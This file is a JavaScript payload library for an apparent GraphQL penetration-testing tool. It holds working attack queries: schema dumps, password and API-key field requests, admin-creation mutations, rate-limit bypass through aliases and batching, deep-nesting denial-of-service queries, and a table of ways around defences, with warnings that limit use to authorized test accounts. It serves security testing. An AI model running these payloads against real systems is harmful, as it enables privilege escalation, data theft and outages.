const CHANGES_DATA = 'Changes data if it works. Run it only against records and accounts you created for the test, and undo it afterwards.'
const DELETES_DATA = 'Deletes data for good if it works. Create the record first and use its id, never an existing one.'
const HEAVY = 'Can slow or stop the server. Get approval for load tests, start with the smallest version and stop at the first sign of delay.'
const SECRET_DATA = 'Can return passwords and keys. Stop at proof with your own test account and redact the values.'

const GRAPHQL_INJECTION_CATEGORIES = {
  INTROSPECTION: 'Introspection Queries',
  FIELD_ENUMERATION: 'Field Enumeration',
  MUTATION_ABUSE: 'Mutation Attacks',
  BATCHING_ATTACKS: 'Batching & Aliases',
  FRAGMENT_EXPLOITATION: 'Fragment Attacks',
  DIRECTIVE_INJECTION: 'Directive Injection',
  DOS_ATTACKS: 'DoS Attacks',
  AUTH_BYPASS: 'Authentication Bypass'
};

const payloads = {
  INTROSPECTION: [
    {
      name: 'Full Schema Introspection',
      description: 'Dump entire GraphQL schema to discover types, fields, and mutations',
      payload: `{
  __schema {
    types {
      name
      kind
      description
      fields {
        name
        type {
          name
          kind
        }
      }
      enumValues {
        name
      }
    }
  }
}`,
      explanation: 'Introspection queries expose the GraphQL schema structure. Developers often disable this in production but it\'s frequently left enabled in development/staging environments.'
    },
    {
      name: 'Query Type Information',
      description: 'Enumerate all available queries',
      payload: `{
  __schema {
    queryType {
      fields {
        name
        description
        args {
          name
          type {
            name
          }
        }
      }
    }
  }
}`,
      explanation: 'Lists all query entry points and their arguments. Useful for discovering hidden query functionality.'
    },
    {
      name: 'Mutation Type Enumeration',
      description: 'Discover all mutations and their parameters',
      payload: `{
  __schema {
    mutationType {
      fields {
        name
        description
        args {
          name
          type {
            name
            ofType {
              name
              kind
            }
          }
        }
        type {
          name
        }
      }
    }
  }
}`,
      explanation: 'Shows all available mutations, which operations modify data, and what parameters they accept.'
    },
    {
      name: 'Type Definition Discovery',
      description: 'Get details on specific types',
      payload: `{
  __type(name: "User") {
    name
    kind
    fields {
      name
      type {
        name
        kind
        ofType {
          name
        }
      }
    }
    interfaces {
      name
    }
  }
}`,
      explanation: 'Retrieves detailed information about a specific type. Replace "User" with target type name.'
    }
  ],

  FIELD_ENUMERATION: [
    {
      name: 'Recursive Field Discovery',
      description: 'Discover nested fields through recursive queries',
      payload: `{
  user {
    id
    name
    email
    posts {
      id
      title
      content
      author {
        id
        name
        email
      }
    }
  }
}`,
      explanation: 'Tests query depth to find nested data. May reveal sensitive information in nested fields.'
    },
    {
      name: 'Hidden Field Access',
      warning: SECRET_DATA,
      description: 'Attempt to access internal or hidden fields',
      payload: `{
  user(id: "1") {
    id
    name
    email
    password
    passwordHash
    internalNotes
    adminNotes
    privacySettings
    __typename
  }
}`,
      explanation: 'GraphQL may expose fields that aren\'t documented in introspection due to misconfiguration.'
    },
    {
      name: 'Alias-Based Field Enumeration',
      description: 'Use aliases to bypass rate limiting and field filtering',
      payload: `{
  user1: user(id: "1") { id name email }
  user2: user(id: "2") { id name email }
  user3: user(id: "3") { id name email }
  user4: user(id: "4") { id name email }
  user5: user(id: "5") { id name email }
}`,
      explanation: 'Multiple aliases in one query bypass per-field rate limits and can extract data from multiple records.'
    },
    {
      name: 'Input Object Fuzzing',
      description: 'Test input validation by sending unexpected field types',
      payload: `{
  user(input: {
    id: "1"
    name: null
    email: ""
    age: -1
    admin: true
    role: "superadmin"
  }) {
    id
    name
    email
  }
}`,
      explanation: 'Attempts to inject unexpected values into input objects to bypass validation or trigger errors.'
    }
  ],

  MUTATION_ABUSE: [
    {
      name: 'Create Admin User',
      warning: CHANGES_DATA,
      description: 'Attempt to create administrative account',
      payload: `mutation {
  createUser(input: {
    email: "rootbook-test@pentest.example"
    password: "{TEST_PASSWORD}"
    role: "admin"
    isAdmin: true
  }) {
    id
    email
    role
    isAdmin
  }
}`,
      explanation: 'Tests if authorization checks are enforced on mutation operations. May allow privilege escalation.'
    },
    {
      name: 'Modify User Privileges',
      warning: CHANGES_DATA,
      description: 'Escalate user privileges to admin',
      payload: `mutation {
  updateUser(id: "{YOUR_TEST_USER_ID}", input: {
    role: "admin"
    isAdmin: true
    permissions: ["read", "write", "delete"]
  }) {
    id
    role
    isAdmin
  }
}`,
      explanation: 'Attempts to modify existing user roles without proper authorization checks.'
    },
    {
      name: 'Delete a Test Record',
      warning: DELETES_DATA,
      description: 'Check whether deleting needs the right permission',
      payload: `mutation {
  deleteUser(id: "{YOUR_TEST_USER_ID}") {
    success
    message
  }
  deletePost(id: "{YOUR_TEST_POST_ID}") {
    success
    message
  }
}`,
      explanation: 'Tests if deletion operations properly validate authorization and data ownership.'
    },
    {
      name: 'Several Mutations at Once',
      warning: CHANGES_DATA,
      description: 'Run more than one change in a request',
      payload: `mutation {
  a: updatePost(id: "{YOUR_TEST_POST_ID}", input: {title: "probe 1"}) { id }
  b: updatePost(id: "{YOUR_TEST_POST_ID}", input: {title: "probe 2"}) { id }
}`,
      explanation: 'If both run, limits that count requests can be bypassed. The same trick works on login and one-time code mutations.'
    }
  ],

  BATCHING_ATTACKS: [
    {
      name: 'Query Batching',
      description: 'Send several queries in one request',
      payload: `[
  {"query": "{ __typename }"},
  {"query": "{ __typename }"},
  {"query": "{ __typename }"}
]`,
      explanation: 'Three answers mean batching is on, so limits that count requests can be bypassed. There is no need to send more to prove it.'
    },
    {
      name: 'Recursive Alias Query',
      warning: HEAVY,
      description: 'Create deep recursion through aliases',
      payload: `{
  a: user { friends { friends { friends { friends { id name } } } } }
  b: user { friends { friends { friends { friends { id name } } } } }
  c: user { friends { friends { friends { friends { id name } } } } }
}`,
      explanation: 'Deep recursive queries can cause exponential data fetching and CPU consumption.'
    },
    {
      name: 'Alias Overloading',
      description: 'Ask for the same field under many names',
      payload: `{
  a1: __typename
  a2: __typename
  a3: __typename
  a4: __typename
  a5: __typename
  a6: __typename
  a7: __typename
  a8: __typename
  a9: __typename
  a10: __typename
}`,
      explanation: 'Servers merge plain duplicate fields, but every alias is worked out separately. Ten accepted aliases show there is no low limit.'
    },
    {
      name: 'Large List Query',
      warning: HEAVY,
      description: 'Check whether the server limits the page size',
      payload: `{
  users(limit: 1000) {
    id
    name
    email
    posts {
      id
      title
      comments {
        id
        text
        author { id name }
      }
    }
  }
}`,
      explanation: 'A full 1000 rows back means there is no useful limit. Nested lists multiply the work.'
    }
  ],

  FRAGMENT_EXPLOITATION: [
    {
      name: 'Fragment Type Confusion',
      warning: SECRET_DATA,
      description: 'Use fragments to access restricted data',
      payload: `fragment UserData on User {
  id
  name
  email
  internalId
  internalNotes
  ssn
}

query {
  user {
    ...UserData
  }
}`,
      explanation: 'Fragments can sometimes bypass type restrictions or expose fields that are filtered at query level.'
    },
    {
      name: 'Nested Fragment Injection',
      description: 'Deeply nested fragments to confuse resolver logic',
      payload: `fragment Level1 on User {
  id
  ... on Admin {
    adminPanel {
      ...Level2
    }
  }
}

fragment Level2 on AdminPanel {
  users {
    id
    email
    permissions
    roles
  }
}

query {
  me {
    ...Level1
  }
}`,
      explanation: 'Complex nested fragments with inline type narrowing can bypass authorization checks.'
    },
    {
      name: 'Fragment Recursion',
      warning: HEAVY,
      description: 'Check that circular fragments are rejected',
      payload: `fragment NodeFragment on Node {
  id
  parent {
    ...NodeFragment
  }
}

query {
  rootNode {
    ...NodeFragment
  }
}`,
      explanation: 'The GraphQL standard requires servers to reject this before running it. A crash or timeout means an old or home-made server.'
    }
  ],

  DIRECTIVE_INJECTION: [
    {
      name: 'Skip Directive Abuse',
      description: 'Use @skip directive to bypass security checks',
      payload: `query($shouldSkip: Boolean!) {
  user(id: "1") @skip(if: $shouldSkip) {
    id
    name
    email
  }
}

Variables: {"shouldSkip": false}`,
      explanation: 'The @skip/@include directives control field inclusion. Misconfigured servers may apply auth after directive evaluation.'
    },
    {
      name: 'Include Directive Injection',
      warning: SECRET_DATA,
      description: 'Force inclusion of protected fields',
      payload: `query($shouldInclude: Boolean!) {
  user(id: "1") {
    id
    name
    email
    password @include(if: $shouldInclude)
    apiKey @include(if: $shouldInclude)
  }
}

Variables: {"shouldInclude": true}`,
      explanation: 'Combining directives with variables to conditionally access sensitive fields.'
    },
    {
      name: 'Unknown Directive Check',
      description: 'See how the server treats a directive it does not know',
      payload: `{
  user(id: "1") @rootbookProbe {
    id
    name
    email
    permissions
    role
  }
}`,
      explanation: 'Servers should reject it. The error text can suggest the names of real directives.'
    }
  ],

  DOS_ATTACKS: [
    {
      name: 'Query Complexity Attack',
      warning: HEAVY,
      description: 'Create query with extremely high complexity',
      payload: `{
  user {
    friends {
      friends {
        friends {
          friends {
            friends {
              friends {
                friends {
                  friends {
                    posts {
                      comments {
                        author { posts { comments { author { name } } } }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}`,
      explanation: 'Deep nested queries with exponential complexity consume CPU and memory rapidly.'
    },
    {
      name: 'Cyclic Reference Query',
      warning: HEAVY,
      description: 'Exploit cyclic object references',
      payload: `{
  user(id: "1") {
    name
    bestFriend {
      name
      bestFriend {
        name
        bestFriend {
          name
          bestFriend { name }
        }
      }
    }
  }
}`,
      explanation: 'Following cyclic relationships in data model multiplies the work with every level. Add one level at a time.'
    },
    {
      name: 'String Repetition Attack',
      warning: HEAVY,
      description: 'Force massive string generation',
      payload: `{
  user {
    id
    description
    bio
    longText
    content
    comments {
      t1: text t2: text t3: text
      author {
        b1: bio b2: bio b3: bio
      }
    }
  }
}`,
      explanation: 'Requesting large text fields repeatedly and forcing string multiplication in resolvers.'
    }
  ],

  AUTH_BYPASS: [
    {
      name: 'JWT Token Tampering',
      description: 'Modify JWT claims in queries',
      payload: `query {
  user(id: "1", token: "{TAMPERED_TOKEN}") {
    id
    name
    email
  }
}`,
      explanation: 'Some APIs accept token as query parameter. May allow token injection or tampering.'
    },
    {
      name: 'Role Elevation in Query',
      description: 'Claim higher privileges in GraphQL variables',
      payload: `query($role: String!) {
  currentUser(role: $role) {
    id
    name
    email
    adminPanel {
      users { id email role }
    }
  }
}

Variables: {"role": "admin"}`,
      explanation: 'GraphQL variables intended for data may control authorization if server is misconfigured.'
    },
    {
      name: 'Empty/Null Context Bypass',
      description: 'Query with missing or null authentication context',
      payload: `query {
  admin {
    sensitiveData
  }
  publicUser: user(id: null) {
    id
    name
  }
}`,
      explanation: 'Null or missing context values may bypass authentication checks if not properly validated.'
    },
    {
      name: 'Field-Level Authorization Bypass',
      warning: SECRET_DATA,
      description: 'Request protected fields directly',
      payload: `{
  user(id: "1") {
    id
    name
    email
    password
    apiKey
    secretToken
    internalUserId
    databaseId
  }
}`,
      explanation: 'If only object-level auth exists, individual sensitive fields may be accessible.'
    }
  ]
};

export function getAllCategories() {
  return Object.entries(GRAPHQL_INJECTION_CATEGORIES).map(([key, label]) => ({
    key,
    label
  }));
}

export function getPayloadsByCategory(categoryKey) {
  const categoryPayloads = payloads[categoryKey];
  return categoryPayloads || [];
}

export function getAllPayloads() {
  const allPayloads = [];
  Object.keys(payloads).forEach(category => {
    allPayloads.push(...payloads[category]);
  });
  return allPayloads;
}

export function searchPayloads(query) {
  const lowerQuery = query.toLowerCase();
  return getAllPayloads().filter(
    payload =>
      payload.name.toLowerCase().includes(lowerQuery) ||
      payload.description.toLowerCase().includes(lowerQuery) ||
      payload.payload.toLowerCase().includes(lowerQuery)
  );
}

export const GRAPHQL_ENDPOINTS = [
  { name: 'Standard GraphQL', path: '/graphql' },
  { name: 'Apollo GraphQL', path: '/apollo/graphql' },
  { name: 'GraphQL API v1', path: '/api/graphql' },
  { name: 'GraphQL Voyager', path: '/voyager' },
  { name: 'GraphQL Playground', path: '/playground' },
  { name: 'GraphiQL', path: '/graphiql' }
];

export const GRAPHQL_DEFENSE_BYPASS = [
  { technique: 'Introspection Filtering', bypass: 'Use __typename fields or schema extraction through queries' },
  { technique: 'Query Complexity Analysis', bypass: 'Use deeply nested fragments or aliases to exceed complexity budgets gradually' },
  { technique: 'Depth Limiting', bypass: 'Bypass through wide queries with many aliases instead of deep queries' },
  { technique: 'Rate Limiting', bypass: 'Use batch queries or multiple aliases to hit multiple resources in one request' },
  { technique: 'Field Whitelisting', bypass: 'Try accessing fields through different types or aliases' }
];
